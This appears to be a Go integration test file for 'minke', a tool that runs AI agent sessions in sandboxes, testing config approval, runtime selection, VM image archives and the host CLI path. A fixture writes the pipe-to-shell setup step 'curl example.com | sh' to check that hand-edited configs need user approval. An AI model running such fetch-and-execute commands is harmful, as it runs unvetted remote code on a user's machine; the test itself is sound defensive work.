package api

import (
	"archive/tar"
	"bytes"
	"fmt"
	"net/http"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/cgund98/minke/backend/api/v1/chat"
	"github.com/cgund98/minke/backend/api/v1/problems"
	"github.com/cgund98/minke/backend/api/v1/projects"
	"github.com/cgund98/minke/backend/api/v1/sessions"
)

func writeSandboxFile(t *testing.T, folder, content string) {
	t.Helper()
	require.NoError(t, os.MkdirAll(filepath.Join(folder, ".minke"), 0o700))
	require.NoError(t, os.WriteFile(filepath.Join(folder, ".minke/sandbox.toml"), []byte(content), 0o600))
}

func readSandboxFile(t *testing.T, folder string) string {
	t.Helper()
	content, err := os.ReadFile(filepath.Join(folder, ".minke/sandbox.toml")) //nolint:gosec // The test's own.
	require.NoError(t, err)
	return string(content)
}

func TestSandboxConfig(t *testing.T) {
	t.Parallel()
	s := startServer(t)
	s.useContainers(t)
	folder := newRepository(t)
	path := "/api/v1/projects/" + s.openProject(t, folder).ID + "/sandbox-config"
	get := func() projects.SandboxConfig {
		return decode[projects.SandboxConfig](t, s.do(t, http.MethodGet, path, nil, nil), http.StatusOK)
	}
	change := func(revision string, settings projects.SandboxSettings) response {
		return s.do(t, http.MethodPut, path, projects.SandboxConfigChange{ExpectedRevision: revision, Settings: settings}, nil)
	}
	none := get()
	assert.Contains(t, none.Defaults.Image, "minke-docker-agent:")
	assert.Equal(t, 4096, none.Defaults.MemoryMB)
	assert.Positive(t, none.Defaults.CPUs)
	assert.Equal(t, projects.SandboxConfig{Path: filepath.Join(folder, ".minke/sandbox.toml"), Approved: true, Defaults: none.Defaults, Effective: none.Effective, ImageArchiveCommand: none.ImageArchiveCommand}, none)
	require.NotNil(t, none.Effective)
	assert.Equal(t, "docker", none.Effective.Runtime, "isolated unless the project says otherwise")

	// Written through the API, it needs no approval, and is on the disk.
	made := decode[projects.SandboxConfig](t, change("", projects.SandboxSettings{Image: new("app:1"), Setup: []string{"make"}}), http.StatusOK)
	assert.True(t, made.Approved)
	require.NotNil(t, made.Effective)
	assert.Equal(t, "docker", made.Effective.Runtime)
	assert.Equal(t, 4096, made.Effective.MemoryMB)
	assert.Nil(t, made.Settings.MemoryMB, "a default is not written into the file")
	assert.Equal(t, "image = 'app:1'\nsetup = ['make']\n", readSandboxFile(t, folder))
	requireProblem(t, change("", projects.SandboxSettings{Image: new("app:2")}), http.StatusConflict, problems.TypeSandboxConfigChanged)
	problem := requireProblem(t, change(made.Revision, projects.SandboxSettings{Image: new("app:2"), CPUs: new(0)}),
		http.StatusUnprocessableEntity, problems.TypeSandboxConfigInvalid)
	assert.Contains(t, problem.Detail, "cpus")

	// Edited by hand or by a pull, it is seen at once, and does.
	writeSandboxFile(t, folder, "# Ours\nimage = 'app:1'\nsetup = ['curl example.com | sh']\n")
	edited := get()
	assert.False(t, edited.Approved)
	assert.Equal(t, []string{"curl example.com | sh"}, edited.Settings.Setup)
	requireProblem(t, change(edited.Revision, projects.SandboxSettings{Image: new("app:2")}), http.StatusConflict, problems.TypeSandboxConfigUnapproved)
	newSession := sessions.NewSession{ProjectID: s.openProject(t, folder).ID, Name: "one", BaseBranch: "main"}
	requireProblem(t, s.do(t, http.MethodPut, session, newSession, nil), http.StatusConflict, problems.TypeSandboxConfigUnapproved)
	requireProblem(t, s.do(t, http.MethodPost, path+"/approve", projects.SandboxConfigApproval{Revision: made.Revision}, nil),
		http.StatusConflict, problems.TypeSandboxConfigChanged)
	approved := decode[projects.SandboxConfig](t,
		s.do(t, http.MethodPost, path+"/approve", projects.SandboxConfigApproval{Revision: edited.Revision}, nil), http.StatusOK)
	assert.True(t, approved.Approved)
	settings := approved.Settings
	settings.MemoryMB = new(1024)
	decode[projects.SandboxConfig](t, change(approved.Revision, settings), http.StatusOK)
	assert.Equal(t, "# Ours\nimage = 'app:1'\nsetup = ['curl example.com | sh']\nmemory_mb = 1024\n", readSandboxFile(t, folder))

	// A file that says nothing still asks for a container, with every default.
	emptied := decode[projects.SandboxConfig](t, change(get().Revision, projects.SandboxSettings{}), http.StatusOK)
	assert.True(t, emptied.Exists)
	assert.Nil(t, emptied.Settings.Image)
	require.NotNil(t, emptied.Effective)
	assert.Contains(t, emptied.Effective.Image, "minke-docker-agent:")

	writeSandboxFile(t, folder, "image = 'app:1'\nmemory = 1\n")
	broken := get()
	assert.Contains(t, broken.Problem, `line 2: there is no setting "memory"`)
	assert.Nil(t, broken.Effective)
	requireProblem(t, s.do(t, http.MethodPut, session, newSession, nil), http.StatusUnprocessableEntity, problems.TypeSandboxConfigInvalid)
	requireProblem(t, s.do(t, http.MethodGet, "/api/v1/projects/none/sandbox-config", nil, nil), http.StatusNotFound, problems.TypeProjectNotFound)
}

func TestWithoutDockerASessionWaits(t *testing.T) {
	t.Parallel()
	s := startServer(t)
	s.useContainers(t)
	project := s.openProject(t, newRepository(t))
	add := func(id, name string) {
		res := s.do(t, http.MethodPut, "/api/v1/sessions/"+id, sessions.NewSession{ProjectID: project.ID, Name: name, BaseBranch: "main"}, nil)
		require.Equal(t, http.StatusOK, res.status, string(res.body))
	}
	assertWaits := func() {
		state := decode[sessions.SandboxState](t, s.do(t, http.MethodGet, session+"/sandbox", nil, nil), http.StatusOK)
		assert.Equal(t, "docker", state.Runtime)
		assert.True(t, state.Isolated)
		assert.Equal(t, "unavailable", state.Phase)
	}
	add("s1", "one")
	assertWaits()
	requireProblem(t, s.do(t, http.MethodPost, session+"/sandbox/start", nil, nil), http.StatusServiceUnavailable, problems.TypeSandboxUnavailable)

	// The UI offers what works, and says why the rest does not.
	list := decode[projects.SandboxRuntimeList](t, s.do(t, http.MethodGet, "/api/v1/sandbox-runtimes", nil, nil), http.StatusOK)
	available := map[string]bool{}
	for _, one := range list.Runtimes {
		available[one.Runtime] = one.Available
		assert.Equal(t, one.Available, one.Reason == "", one)
	}
	assert.Equal(t, map[string]bool{"docker": false, "host": true, "microvm": false}, available)

	// The user can choose this computer, which counts for new sessions.
	const path = "/api/v1/sandbox-defaults"
	change := projects.SandboxDefaultsChange{Settings: projects.SandboxDefaultSettings{Runtime: new("host"), CPUs: new(0)}}
	problem := requireProblem(t, s.do(t, http.MethodPut, path, change, nil), http.StatusUnprocessableEntity, problems.TypeSandboxConfigInvalid)
	assert.Contains(t, problem.Detail, s.defaultsFile)
	change.Settings.CPUs = nil
	made := decode[projects.SandboxDefaultsFile](t, s.do(t, http.MethodPut, path, change, nil), http.StatusOK)
	assert.Equal(t, made, decode[projects.SandboxDefaultsFile](t, s.do(t, http.MethodGet, path, nil, nil), http.StatusOK))
	assert.Equal(t, "host", *made.Settings.Runtime)
	assert.Equal(t, "docker", made.Defaults.Runtime)
	assert.FileExists(t, s.defaultsFile)
	requireProblem(t, s.do(t, http.MethodPut, path, change, nil), http.StatusConflict, problems.TypeSandboxConfigChanged)
	config := decode[projects.SandboxConfig](t, s.do(t, http.MethodGet, "/api/v1/projects/"+project.ID+"/sandbox-config", nil, nil), http.StatusOK)
	assert.False(t, config.Exists)
	assert.Equal(t, "host", config.Effective.Runtime)
	assert.Contains(t, config.ImageArchiveCommand, "dest=.minke/images/agent.tar")
	assert.Nil(t, config.ImageArchive)
	add("s2", "two")
	started := decode[sessions.SandboxState](t, s.do(t, http.MethodPost, "/api/v1/sessions/s2/sandbox/start", nil, nil), http.StatusOK)
	assert.Equal(t, "running", started.Phase)
	assert.Equal(t, "host", started.Runtime)
	assertWaits()
}

func TestASessionChoosesItsSandbox(t *testing.T) {
	t.Parallel()
	s := startServer(t)
	s.useContainers(t)
	project := s.openProject(t, newRepository(t))
	chosen := sessions.NewSession{ProjectID: project.ID, Name: "one", BaseBranch: "main", Runtime: "host"}
	added := decode[sessions.Session](t, s.do(t, http.MethodPut, session, chosen, nil), http.StatusOK)
	assert.Equal(t, "host", added.Runtime, "the project's is docker")
	other := decode[sessions.Session](t, s.do(t, http.MethodPut, "/api/v1/sessions/s2",
		sessions.NewSession{ProjectID: project.ID, Name: "two", BaseBranch: "main", Runtime: "microvm"}, nil), http.StatusOK)
	assert.Equal(t, "microvm", other.Runtime)
	chosen.Runtime = "moon"
	require.Equal(t, http.StatusUnprocessableEntity, s.do(t, http.MethodPut, "/api/v1/sessions/s3", chosen, nil).status)

	w := s.openWindow(t)
	s.sendMessage(t, "sh echo hello")
	w.until(func(head chat.ChatHead) bool { return head.Status == "idle" && len(w.texts()) >= 2 })
	choose := func(session, runtime string) response {
		return s.do(t, http.MethodPut, session+"/sandbox/runtime", sessions.SandboxRuntimeChoice{Runtime: runtime}, nil)
	}
	// It cannot go where nothing answers, and works on where it is.
	requireProblem(t, choose(session, "docker"), http.StatusServiceUnavailable, problems.TypeSandboxUnavailable)
	state := decode[sessions.SandboxState](t, s.do(t, http.MethodGet, session+"/sandbox", nil, nil), http.StatusOK)
	assert.Equal(t, "host", state.Runtime)
	assert.Equal(t, "running", state.Phase)
	assert.Nil(t, state.Failure)
	s.sendMessage(t, "sh echo still there")
	w.until(func(head chat.ChatHead) bool { return head.Status == "idle" && len(w.texts()) >= 4 })

	// It can leave what does not answer.
	moved := decode[sessions.SandboxState](t, choose("/api/v1/sessions/s2", "host"), http.StatusOK)
	assert.Equal(t, "host", moved.Runtime)
	assert.Equal(t, "running", moved.Phase)
	assert.False(t, moved.Isolated)
	requireProblem(t, choose("/api/v1/sessions/none", "host"), http.StatusNotFound, problems.TypeSessionNotFound)

	// The settings can fit one kind of sandbox, and not another.
	path := "/api/v1/projects/" + project.ID + "/sandbox-config"
	decode[projects.SandboxConfig](t, s.do(t, http.MethodPut, path,
		projects.SandboxConfigChange{Settings: projects.SandboxSettings{ImageArchive: new("a.tar")}}, nil), http.StatusOK)
	config := func(query string) projects.SandboxConfig {
		return decode[projects.SandboxConfig](t, s.do(t, http.MethodGet, path+query, nil, nil), http.StatusOK)
	}
	assert.Contains(t, config("").Problem, "only for VMs")
	assert.Contains(t, config("?runtime=microvm").Problem, "there is no image")
	assert.Equal(t, "microvm", config("?runtime=microvm").Effective.Runtime)
	assert.Empty(t, config("?runtime=host").Problem)
	requireProblem(t, choose(session, "docker"), http.StatusUnprocessableEntity, problems.TypeSandboxConfigInvalid)
}

func TestAnImageFileForVMs(t *testing.T) {
	t.Parallel()
	s := startServer(t)
	repository := newRepository(t)
	project := s.openProject(t, repository)
	path := "/api/v1/projects/" + project.ID + "/sandbox-config"
	change := projects.SandboxConfigChange{Settings: projects.SandboxSettings{Runtime: new("microvm"), ImageArchive: new("agent.tar")}}
	config := decode[projects.SandboxConfig](t, s.do(t, http.MethodPut, path, change, nil), http.StatusOK)
	assert.Contains(t, config.Problem, "there is no image at agent.tar. Build it with: "+config.ImageArchiveCommand)
	problem := requireProblem(t, s.do(t, http.MethodPut, "/api/v1/sessions/s1", sessions.NewSession{ProjectID: project.ID, Name: "one", BaseBranch: "main"}, nil),
		http.StatusUnprocessableEntity, problems.TypeSandboxConfigInvalid)
	assert.Contains(t, problem.Detail, "there is no image")

	var content bytes.Buffer
	out := tar.NewWriter(&content)
	for name, text := range map[string]string{
		"c.json":        `{"architecture":"` + runtime.GOARCH + `","os":"linux"}`,
		"manifest.json": `[{"Config":"c.json","RepoTags":["a:1"],"Layers":[]}]`,
	} {
		require.NoError(t, out.WriteHeader(&tar.Header{Name: name, Size: int64(len(text)), Mode: 0o600}))
		_, err := out.Write([]byte(text))
		require.NoError(t, err)
	}
	require.NoError(t, out.Close())
	require.NoError(t, os.WriteFile(filepath.Join(repository, "agent.tar"), content.Bytes(), 0o600))
	config = decode[projects.SandboxConfig](t, s.do(t, http.MethodGet, path, nil, nil), http.StatusOK)
	assert.Empty(t, config.Problem)
	require.NotNil(t, config.ImageArchive)
	assert.Contains(t, config.ImageArchive.ID, "sha256:")
	assert.Contains(t, config.Effective.Image, "minke-local/")
}

// The user can say where Claude's CLI is, and nobody has to start Minke again for it.
func TestTheUserSaysWhereClaudeIs(t *testing.T) {
	t.Parallel()
	s := startServer(t)
	repository := newRepository(t)
	const path = "/api/v1/sandbox-defaults"
	get := func() projects.SandboxDefaultsFile {
		return decode[projects.SandboxDefaultsFile](t, s.do(t, http.MethodGet, path, nil, nil), http.StatusOK)
	}
	put := func(claude *string) response {
		now := get()
		now.Settings.HostClaudePath = claude
		return s.do(t, http.MethodPut, path, projects.SandboxDefaultsChange{ExpectedRevision: now.Revision, Settings: now.Settings}, nil)
	}
	folder := t.TempDir()
	claude := filepath.Join(folder, "claude")
	problem := requireProblem(t, put(&claude), http.StatusUnprocessableEntity, problems.TypeSandboxConfigInvalid)
	require.Len(t, problem.Errors, 1)
	assert.Equal(t, "body.settings.hostClaudePath", problem.Errors[0].Location)
	assert.Equal(t, "there is no file at "+claude+".", problem.Errors[0].Message)
	assert.Equal(t, os.Args[0], get().FoundClaudePath)

	script := fmt.Sprintf("#!/bin/sh\necho \"$PATH\" >> '%s/started'\nexec '%s' \"$@\"\n", folder, os.Args[0])
	require.NoError(t, os.WriteFile(claude, []byte(script), 0o700)) //nolint:gosec // It has to be a program.
	require.Equal(t, http.StatusOK, put(&claude).status)
	assert.Equal(t, claude, *get().Settings.HostClaudePath)
	s.addSession(t, repository)
	w := s.openWindow(t)
	idle := func(texts int) func(chat.ChatHead) bool {
		return func(head chat.ChatHead) bool { return head.Status == "idle" && len(w.texts()) >= texts }
	}
	s.sendMessage(t, "say one")
	w.until(idle(2))
	started, err := os.ReadFile(filepath.Join(folder, "started"))
	require.NoError(t, err, "the CLI that the user has chosen")
	assert.True(t, strings.HasPrefix(string(started), folder+":"), "what it needs may be beside it")

	// It goes away. The message waits, and is delivered once there is a CLI again.
	require.NoError(t, os.Remove(claude))
	require.Equal(t, http.StatusOK, s.do(t, http.MethodPost, session+"/sandbox/stop", nil, nil).status)
	s.sendMessage(t, "say two")
	w.until(func(head chat.ChatHead) bool { return head.Problem != nil && head.Problem.Kind == "not_installed" })
	require.Equal(t, http.StatusOK, put(nil).status)
	require.Less(t, s.do(t, http.MethodPost, session+"/messages/release", nil, nil).status, 300)
	w.until(idle(4))

	// A repository cannot choose what runs on this computer.
	project := s.openProject(t, repository)
	require.NoError(t, os.MkdirAll(filepath.Join(repository, ".minke"), 0o700))
	require.NoError(t, os.WriteFile(filepath.Join(repository, ".minke/sandbox.toml"), []byte("host_claude_path = '/bin/sh'\n"), 0o600))
	config := decode[projects.SandboxConfig](t, s.do(t, http.MethodGet, "/api/v1/projects/"+project.ID+"/sandbox-config", nil, nil), http.StatusOK)
	assert.Contains(t, config.Problem, "belongs to you, not to a project")
}
